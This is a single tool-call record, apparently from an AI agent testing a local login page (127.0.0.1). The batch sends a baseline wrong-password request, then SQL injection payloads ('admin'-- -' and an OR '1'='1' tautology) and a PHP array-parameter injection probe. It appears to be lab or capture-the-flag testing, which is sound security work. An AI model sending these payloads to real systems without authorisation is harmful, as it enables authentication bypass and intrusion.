# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"baseline_wrong_creds","params":{"form":{"password":"wrongpass","username":"admin"},"max-body-size":2048,"method":"POST","timeout":10,"url":"http://127.0.0.1:32921/index.php"},"reason":"错误口令基线响应","tool_name":"do_http_request"},{"identifier":"sqli_comment","params":{"form":{"password":"x","username":"admin'-- -"},"max-body-size":2048,"method":"POST","timeout":10,"url":"http://127.0.0.1:32921/index.php"},"reason":"SQL 注入注释符闭合","tool_name":"do_http_request"},{"identifier":"sqli_or_true","params":{"form":{"password":"x","username":"admin' OR '1'='1"},"max-body-size":2048,"method":"POST","timeout":10,"url":"http://127.0.0.1:32921/index.php"},"reason":"SQL 注入 OR 恒真","tool_name":"do_http_request"},{"identifier":"array_injection","params":{"body":"username[]=admin\u0026password[]=x","content-type":"application/x-www-form-urlencoded","max-body-size":2048,"method":"POST","timeout":10,"url":"http://127.0.0.1:32921/index.php"},"reason":"PHP 数组注入探测","tool_name":"do_http_request"}],"identifier":"login_probe_batch"}
```

